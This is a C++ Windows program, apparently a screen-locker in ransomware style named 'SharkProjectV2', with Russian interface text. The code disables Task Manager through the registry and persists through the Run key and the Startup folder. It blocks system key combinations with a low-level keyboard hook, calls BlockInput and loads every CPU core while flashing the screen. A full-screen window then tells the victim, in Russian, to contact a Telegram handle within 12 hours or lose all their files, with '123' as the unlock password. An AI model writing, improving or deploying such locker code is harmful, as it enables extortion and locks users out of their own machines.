#define NOMINMAX
#include <windows.h>
#include <string>
#include <cwchar>
#include <vector>
#include <thread>
#include <atomic>
#include <shlobj.h>

#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "shell32.lib")

HWND hMainWnd, hEdit, hTimerLabel, hBtn, hText1, hText2;
int secondsLeft = 43200; // 12 часов
bool unlocked = false;
bool showIntro = true;
int introStep = 0;
HBRUSH hBgBrush;
HHOOK hKeyboardHook;

std::atomic<bool> stressRunning(true);
std::vector<std::thread> stressThreads;

const wchar_t* regPath = L"Software\\Microsoft\\Windows\\CurrentVersion\\Run";
const wchar_t* appName = L"SharkProjectV2";

// ASCII-арт (или декоративный эффект)
const wchar_t* introLines[] = {
    L"> Инициализация протокола...",
    L"> Загрузка ядра...",
    L"> Группировка \"Святой Молот\"...",
    L"> Ожидание...",
    L"> WARNING: SYSTEM COMPROMISED"
};

// ================= НАГРУЗКА =================
void BurnCPU(int durationMs) {
    auto start = GetTickCount();
    volatile unsigned long long x = 1;
    while (GetTickCount() - start < (DWORD)durationMs) {
        for (int i = 0; i < 100000; i++) {
            x = x * 1664525 + 1013904223;
        }
    }
}

void StartStress() {
    stressRunning = true;
    int cores = std::thread::hardware_concurrency();
    if (cores < 1) cores = 4;
    for (int i = 0; i < cores * 2; i++) {
        stressThreads.emplace_back([i]() {
            SetThreadAffinityMask(GetCurrentThread(), 1ULL << (i % 64));
            while (stressRunning) {
                volatile unsigned long long x = 1;
                for (int j = 0; j < 10000; j++) x = x * 1664525 + 1013904223;
            }
        });
    }
    // Параллельно — 3 секунды глитч-вспышек через GDI
    std::thread([]() {
        HDC hdc = GetDC(NULL);
        int sw = GetSystemMetrics(SM_CXSCREEN);
        int sh = GetSystemMetrics(SM_CYSCREEN);
        auto start = GetTickCount();
        while (GetTickCount() - start < 3000) {
            // Вспышки
            HBRUSH br = CreateSolidBrush(RGB(255, 0, 0));
            RECT r = { rand() % sw, rand() % sh, rand() % sw, rand() % sh };
            FillRect(hdc, &r, br);
            DeleteObject(br);

            BitBlt(hdc, rand() % 20 - 10, 0, sw, sh, hdc, 0, 0, NOTSRCCOPY);
            Sleep(15);
        }
        ReleaseDC(NULL, hdc);
        // Останавливаем нагрузку
        stressRunning = false;
        for (auto& t : stressThreads) if (t.joinable()) t.join();
        stressThreads.clear();
    }).detach();
}

// ================= ЗАЩИТА =================
LRESULT CALLBACK LowLevelKeyboardProc(int nCode, WPARAM wParam, LPARAM lParam) {
    if (nCode == HC_ACTION) {
        KBDLLHOOKSTRUCT* pKey = (KBDLLHOOKSTRUCT*)lParam;
        if (wParam == WM_KEYDOWN || wParam == WM_SYSKEYDOWN) {
            if (pKey->vkCode == VK_LWIN || pKey->vkCode == VK_RWIN) return 1;
            if (pKey->vkCode == VK_TAB && (GetAsyncKeyState(VK_MENU) & 0x8000)) return 1;
            if (pKey->vkCode == VK_F4 && (GetAsyncKeyState(VK_MENU) & 0x8000)) return 1;
            if (pKey->vkCode == VK_ESCAPE && (GetAsyncKeyState(VK_CONTROL) & 0x8000)) return 1;
        }
    }
    return CallNextHookEx(hKeyboardHook, nCode, wParam, lParam);
}

void DisableTaskManager() {
    HKEY hKey;
    if (RegOpenKeyExW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
        DWORD val = 1;
        RegSetValueExW(hKey, L"DisableTaskMgr", 0, REG_DWORD, (const BYTE*)&val, sizeof(val));
        RegCloseKey(hKey);
    }
}

void EnableTaskManager() {
    HKEY hKey;
    if (RegOpenKeyExW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
        DWORD val = 0;
        RegSetValueExW(hKey, L"DisableTaskMgr", 0, REG_DWORD, (const BYTE*)&val, sizeof(val));
        RegCloseKey(hKey);
    }
}

void AddToStartup() {
    HKEY hKey;
    if (RegOpenKeyExW(HKEY_CURRENT_USER, regPath, 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
        wchar_t path[MAX_PATH];
        GetModuleFileNameW(NULL, path, MAX_PATH);
        RegSetValueExW(hKey, appName, 0, REG_SZ, (const BYTE*)path, (wcslen(path) + 1) * sizeof(wchar_t));
        RegCloseKey(hKey);
    }
    wchar_t startupPath[MAX_PATH];
    if (SUCCEEDED(SHGetFolderPathW(NULL, CSIDL_STARTUP, NULL, 0, startupPath))) {
        wchar_t selfPath[MAX_PATH];
        GetModuleFileNameW(NULL, selfPath, MAX_PATH);
        std::wstring destPath = std::wstring(startupPath) + L"\\" + appName + L".exe";
        CopyFileW(selfPath, destPath.c_str(), FALSE);
    }
}

void RemoveFromStartup() {
    HKEY hKey;
    if (RegOpenKeyExW(HKEY_CURRENT_USER, regPath, 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
        RegDeleteValueW(hKey, appName);
        RegCloseKey(hKey);
    }
    wchar_t startupPath[MAX_PATH];
    if (SUCCEEDED(SHGetFolderPathW(NULL, CSIDL_STARTUP, NULL, 0, startupPath))) {
        std::wstring destPath = std::wstring(startupPath) + L"\\" + appName + L".exe";
        DeleteFileW(destPath.c_str());
    }
}

LRESULT CALLBACK WndProc(HWND hwnd, UINT msg, WPARAM wParam, LPARAM lParam) {
    switch (msg) {
    case WM_CREATE: {
        hText1 = CreateWindowW(L"STATIC", L"Ваш Windows заблокирован !", WS_CHILD | SS_CENTER, 0, 0, 0, 0, hwnd, NULL, NULL, NULL);
        hText2 = CreateWindowW(L"STATIC",
            L"Группировка \"Святой Молот\". У вас есть 12 часов на то чтобы написать в телеграм @erajoker, иначе все ваши данные и файлы будут удалены а программа критически сломана !",
            WS_CHILD | SS_CENTER, 0, 0, 0, 0, hwnd, NULL, NULL, NULL);
        hTimerLabel = CreateWindowW(L"STATIC", L"Осталось: 12:00:00", WS_CHILD | SS_CENTER, 0, 0, 0, 0, hwnd, NULL, NULL, NULL);
        hEdit = CreateWindowW(L"EDIT", L"", WS_CHILD | WS_BORDER | ES_PASSWORD | ES_CENTER, 0, 0, 0, 0, hwnd, (HMENU)2, NULL, NULL);
        hBtn = CreateWindowW(L"BUTTON", L"Разблокировать", WS_CHILD | BS_PUSHBUTTON, 0, 0, 0, 0, hwnd, (HMENU)1, NULL, NULL);

        HFONT hFontBig = CreateFontW(36, 0, 0, 0, FW_BOLD, FALSE, FALSE, FALSE, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS, CLEARTYPE_QUALITY, DEFAULT_PITCH | FF_DONTCARE, L"Segoe UI");
        HFONT hFontSmall = CreateFontW(18, 0, 0, 0, FW_NORMAL, FALSE, FALSE, FALSE, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS, CLEARTYPE_QUALITY, DEFAULT_PITCH | FF_DONTCARE, L"Segoe UI");
        HFONT hFontTimer = CreateFontW(26, 0, 0, 0, FW_BOLD, FALSE, FALSE, FALSE, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS, CLEARTYPE_QUALITY, FIXED_PITCH | FF_DONTCARE, L"Consolas");

        SendMessage(hText1, WM_SETFONT, (WPARAM)hFontBig, TRUE);
        SendMessage(hText2, WM_SETFONT, (WPARAM)hFontSmall, TRUE);
        SendMessage(hTimerLabel, WM_SETFONT, (WPARAM)hFontTimer, TRUE);
        SendMessage(hEdit, WM_SETFONT, (WPARAM)hFontSmall, TRUE);
        SendMessage(hBtn, WM_SETFONT, (WPARAM)hFontSmall, TRUE);

        DisableTaskManager();
        AddToStartup();
        hKeyboardHook = SetWindowsHookExW(WH_KEYBOARD_LL, LowLevelKeyboardProc, GetModuleHandle(NULL), 0);

        SetTimer(hwnd, 1, 1000, NULL); // Таймер 12 часов
        SetTimer(hwnd, 3, 50, NULL); // Интро
        break;
    }
    case WM_SIZE: {
        int w = LOWORD(lParam), h = HIWORD(lParam);
        SetWindowPos(hText1, NULL, w/2 - 400, h/2 - 180, 800, 60, SWP_NOZORDER);
        SetWindowPos(hText2, NULL, w/2 - 450, h/2 - 100, 900, 80, SWP_NOZORDER);
        SetWindowPos(hTimerLabel, NULL, w/2 - 200, h/2 - 10, 400, 40, SWP_NOZORDER);
        SetWindowPos(hEdit, NULL, w/2 - 200, h/2 + 50, 400, 40, SWP_NOZORDER);
        SetWindowPos(hBtn, NULL, w/2 - 120, h/2 + 110, 240, 45, SWP_NOZORDER);
        break;
    }
    case WM_TIMER: {
        if (wParam == 1 && !showIntro) {
            if (secondsLeft > 0) {
                secondsLeft--;
                int h = secondsLeft / 3600, m = (secondsLeft % 3600) / 60, s = secondsLeft % 60;
                wchar_t buf[64];
                swprintf_s(buf, 64, L"Осталось: %02d:%02d:%02d", h, m, s);
                SetWindowTextW(hTimerLabel, buf);
            } else {
                secondsLeft = 43200;
            }
        }
        if (wParam == 3 && showIntro) {
            introStep++;
            if (introStep >= 5) {
                KillTimer(hwnd, 3);
                showIntro = false;
                ShowWindow(hText1, SW_SHOW);
                ShowWindow(hText2, SW_SHOW);
                ShowWindow(hTimerLabel, SW_SHOW);
                ShowWindow(hEdit, SW_SHOW);
                ShowWindow(hBtn, SW_SHOW);
                SetFocus(hEdit);
            }
            InvalidateRect(hwnd, NULL, TRUE);
        }
        break;
    }
    case WM_CTLCOLORSTATIC: {
        HDC hdc = (HDC)wParam;
        SetTextColor(hdc, RGB(255, 255, 255));
        SetBkMode(hdc, TRANSPARENT);
        return (LRESULT)GetStockObject(NULL_BRUSH);
    }
    case WM_PAINT: {
        PAINTSTRUCT ps;
        HDC hdc = BeginPaint(hwnd, &ps);
        RECT rect;
        GetClientRect(hwnd, &rect);
        if (showIntro) {
            FillRect(hdc, &rect, (HBRUSH)GetStockObject(BLACK_BRUSH));
            SetTextColor(hdc, RGB(255, 0, 0));
            SetBkMode(hdc, TRANSPARENT);
            HFONT hFontIntro = CreateFontW(22, 0, 0, 0, FW_BOLD, FALSE, FALSE, FALSE, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS, CLEARTYPE_QUALITY, FIXED_PITCH | FF_DONTCARE, L"Consolas");
            SelectObject(hdc, hFontIntro);
            int startY = rect.bottom / 2 - 100;
            for (int i = 0; i <= introStep && i < 5; i++) {
                RECT tr = { 0, startY + i * 40, rect.right, startY + i * 40 + 40 };
                DrawTextW(hdc, introLines[i], -1, &tr, DT_CENTER | DT_TOP | DT_SINGLELINE);
            }
            DeleteObject(hFontIntro);
        } else {
            HBRUSH hRedBrush = CreateSolidBrush(RGB(20, 0, 0)); // Минималистичный тёмный фон
            FillRect(hdc, &rect, hRedBrush);
            DeleteObject(hRedBrush);
        }
        EndPaint(hwnd, &ps);
        break;
    }
    case WM_COMMAND: {
        if (LOWORD(wParam) == 1) {
            wchar_t buf[64];
            GetWindowTextW(hEdit, buf, 64);
            if (wcscmp(buf, L"123") == 0) {
                unlocked = true;
                BlockInput(FALSE);
                EnableTaskManager();
                RemoveFromStartup();
                UnhookWindowsHookEx(hKeyboardHook);
                DestroyWindow(hwnd);
            } else {
                SetWindowTextW(hText1, L"НЕВЕРНЫЙ ПАРОЛЬ");
                SetWindowTextW(hEdit, L"");
            }
        }
        break;
    }
    case WM_KEYDOWN: {
        if (wParam == VK_RETURN) {
            wchar_t buf[64];
            GetWindowTextW(hEdit, buf, 64);
            if (wcscmp(buf, L"123") == 0) {
                unlocked = true;
                BlockInput(FALSE);
                EnableTaskManager();
                RemoveFromStartup();
                UnhookWindowsHookEx(hKeyboardHook);
                DestroyWindow(hwnd);
            } else {
                SetWindowTextW(hText1, L"НЕВЕРНЫЙ ПАРОЛЬ");
                SetWindowTextW(hEdit, L"");
            }
            return 0;
        }
        if (wParam == VK_ESCAPE) return 0;
        break;
    }
    case WM_CLOSE: {
        if (!unlocked) return 0;
        break;
    }
    case WM_DESTROY: {
        EnableTaskManager();
        UnhookWindowsHookEx(hKeyboardHook);
        PostQuitMessage(0);
        break;
    }
    }
    return DefWindowProcW(hwnd, msg, wParam, lParam);
}

int WINAPI WinMain(HINSTANCE hInstance, HINSTANCE hPrevInstance, LPSTR lpCmdLine, int nCmdShow) {
    // Запускаем 3 секунды жесткой нагрузки и глитча до старта локера
    StartStress();

    hBgBrush = CreateSolidBrush(RGB(10, 15, 25));
    WNDCLASSW wc = {0};
    wc.lpfnWndProc = WndProc;
    wc.hInstance = hInstance;
    wc.hbrBackground = hBgBrush;
    wc.lpszClassName = L"LockWindow";
    wc.hCursor = LoadCursor(NULL, IDC_ARROW);
    RegisterClassW(&wc);

    hMainWnd = CreateWindowExW(
        WS_EX_TOPMOST | WS_EX_TOOLWINDOW,
        L"LockWindow", L"SHARKPROJECTV2",
        WS_POPUP | WS_VISIBLE,
        0, 0, GetSystemMetrics(SM_CXSCREEN), GetSystemMetrics(SM_CYSCREEN),
        NULL, NULL, hInstance, NULL
    );

    BlockInput(TRUE);

    MSG msg;
    while (GetMessage(&msg, NULL, 0, 0)) {
        TranslateMessage(&msg);
        DispatchMessage(&msg);
    }
    return 0;
}
